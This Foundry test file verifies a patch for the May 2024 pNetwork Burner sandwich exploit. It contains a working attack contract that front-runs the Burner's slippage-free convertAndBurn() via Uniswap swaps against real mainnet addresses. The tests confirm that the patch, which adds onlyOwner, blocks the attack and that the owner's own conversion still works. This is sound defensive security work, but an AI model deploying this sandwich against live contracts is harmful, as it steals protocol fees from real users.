// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the pNetwork Burner (May 2024) sandwich.
//
// The fix (patch/fix.diff): convertAndBurn() gets the contract's existing onlyOwner
// modifier, so outsiders can no longer trigger the Burner's slippage-free
// (minConversionRate = 1) Kyber buy of PNT inside their own sandwich. The patched runtime
// in patch/runtime/<address>.hex is the patched source (patch/src/Burner.sol) compiled
// with the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in "Patched"
// mode.
//
// Run: _shared/run_poc.sh 2024-05-Burner_exp --match-path test/Burner_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IWETHMin is IERC20Min {
    function deposit() external payable;
}

interface IRouterMin {
    function swapExactTokensForTokensSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

interface IBurnerFull {
    function convertAndBurn(address[] calldata tokens) external;
    function owner() external view returns (address);
    function unburnedDestination() external view returns (address);
    function percentageToBurn() external view returns (uint256);
}

IBurnerFull constant BURNER = IBurnerFull(0x4d4d05e1205e3A412ae1469C99e0d954113aa76F);
IERC20Min constant USDT = IERC20Min(0xdAC17F958D2ee523a2206206994597C13D831ec7);
IERC20Min constant WBTC = IERC20Min(0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599);
IERC20Min constant PNT = IERC20Min(0x89Ab32156e46F46D02ade3FEcbe5Fc4243B9AAeD);
IWETHMin constant WETH = IWETHMin(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);
IRouterMin constant ROUTER = IRouterMin(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);

/// The DeFiHackLabs attack from test/Burner_exp.sol (testExploit's body), moved into its
/// own contract so it can run against both versions.
contract BurnerSandwichAttacker {
    function run() external payable {
        WETH.deposit{value: 70 ether}();
        WETH.approve(address(ROUTER), type(uint256).max);
        PNT.approve(address(ROUTER), type(uint256).max);

        address[] memory path = new address[](2);
        path[0] = address(WETH);
        path[1] = address(PNT);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            WETH.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );

        address[] memory tokens = new address[](3);
        tokens[0] = address(0x0);
        tokens[1] = address(WBTC);
        tokens[2] = address(USDT);
        BURNER.convertAndBurn(tokens);

        path[0] = address(PNT);
        path[1] = address(WETH);
        ROUTER.swapExactTokensForTokensSupportingFeeOnTransferTokens(
            PNT.balanceOf(address(this)), 0, path, address(this), block.timestamp
        );

        WETH.transfer(address(0x01), 70 ether); // simulated flash-loan repayment
    }
}

contract BurnerPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0x4d4d05e1205e3a412ae1469c99e0d954113aa76f.hex";
    uint256 constant CAPITAL = 70 ether;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 19_917_290);
        vm.label(address(BURNER), "Burner");
    }

    function _applyPatch() internal {
        vm.etch(address(BURNER), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _newAttacker() internal returns (BurnerSandwichAttacker attacker) {
        attacker = new BurnerSandwichAttacker{salt: bytes32(uint256(0xb0b))}();
        vm.deal(address(this), CAPITAL);
    }

    function _logFees(string memory tag) internal {
        emit log_named_string("--", tag);
        emit log_named_decimal_uint("Burner ETH ", address(BURNER).balance, 18);
        emit log_named_decimal_uint("Burner WBTC", WBTC.balanceOf(address(BURNER)), 8);
        emit log_named_decimal_uint("Burner USDT", USDT.balanceOf(address(BURNER)), 6);
    }

    /// Control: on the original code the sandwich nets the attacker ~1.726 WETH and the
    /// Burner's fees are spent on overpriced PNT.
    function test_vulnerable_sandwichProfits() public {
        BurnerSandwichAttacker attacker = _newAttacker();
        _logFees("vulnerable: before");
        attacker.run{value: CAPITAL}();
        _logFees("vulnerable: after");
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker WETH profit", profit, 18);
        assertGt(profit, 1.7 ether, "sandwich should profit ~1.726 WETH");
        assertEq(address(BURNER).balance, 0, "Burner ETH fees converted");
        assertEq(USDT.balanceOf(address(BURNER)), 0, "Burner USDT fees converted");
    }

    /// The patched contract: the same attack reverts at convertAndBurn() and the Burner
    /// keeps every fee it held.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 ethBefore = address(BURNER).balance;
        uint256 wbtcBefore = WBTC.balanceOf(address(BURNER));
        uint256 usdtBefore = USDT.balanceOf(address(BURNER));
        uint256 pntSupplyBefore = PNT.totalSupply();
        assertGt(ethBefore, 1.5 ether, "fork state: Burner holds ETH fees");

        BurnerSandwichAttacker attacker = _newAttacker();
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        attacker.run{value: CAPITAL}();

        _logFees("patched: after the blocked attack");
        emit log_named_decimal_uint("patched: attacker WETH", WETH.balanceOf(address(attacker)), 18);
        assertEq(WETH.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(address(this).balance, CAPITAL, "the 70 ETH capital never left");
        assertEq(address(BURNER).balance, ethBefore, "Burner keeps its ETH fees");
        assertEq(WBTC.balanceOf(address(BURNER)), wbtcBefore, "Burner keeps its WBTC fees");
        assertEq(USDT.balanceOf(address(BURNER)), usdtBefore, "Burner keeps its USDT fees");
        assertEq(PNT.totalSupply(), pntSupplyBefore, "no PNT burned at a manipulated price");
    }

    /// The patch keeps the Burner working: the owner converts the fees into PNT on the
    /// unmanipulated pool, half is burned and the rest goes to unburnedDestination.
    function test_patched_ownerConvertAndBurnStillWorks() public {
        _applyPatch();
        address owner_ = BURNER.owner();
        address dest = BURNER.unburnedDestination();
        uint256 pct = BURNER.percentageToBurn();
        uint256 supplyBefore = PNT.totalSupply();
        uint256 destBefore = PNT.balanceOf(dest);
        _logFees("patched: before owner conversion");

        address[] memory tokens = new address[](3);
        tokens[0] = address(0x0);
        tokens[1] = address(WBTC);
        tokens[2] = address(USDT);

        vm.prank(makeAddr("outsider"));
        vm.expectRevert(bytes("Ownable: caller is not the owner"));
        BURNER.convertAndBurn(tokens);

        vm.prank(owner_);
        BURNER.convertAndBurn(tokens);
        _logFees("patched: after owner conversion");

        uint256 burned = supplyBefore - PNT.totalSupply();
        uint256 sent = PNT.balanceOf(dest) - destBefore;
        emit log_named_decimal_uint("patched: PNT burned", burned, 18);
        emit log_named_decimal_uint("patched: PNT sent to unburnedDestination", sent, 18);
        assertEq(address(BURNER).balance, 0, "ETH fees converted");
        assertEq(WBTC.balanceOf(address(BURNER)), 0, "WBTC fees converted");
        assertEq(USDT.balanceOf(address(BURNER)), 0, "USDT fees converted");
        assertEq(PNT.balanceOf(address(BURNER)), 0, "Burner keeps no PNT");
        assertGt(burned, 0, "PNT burned");
        assertApproxEqAbs(burned, (burned + sent) * pct / 100, 1, "percentageToBurn of the PNT is burned");
    }

    receive() external payable {}
}
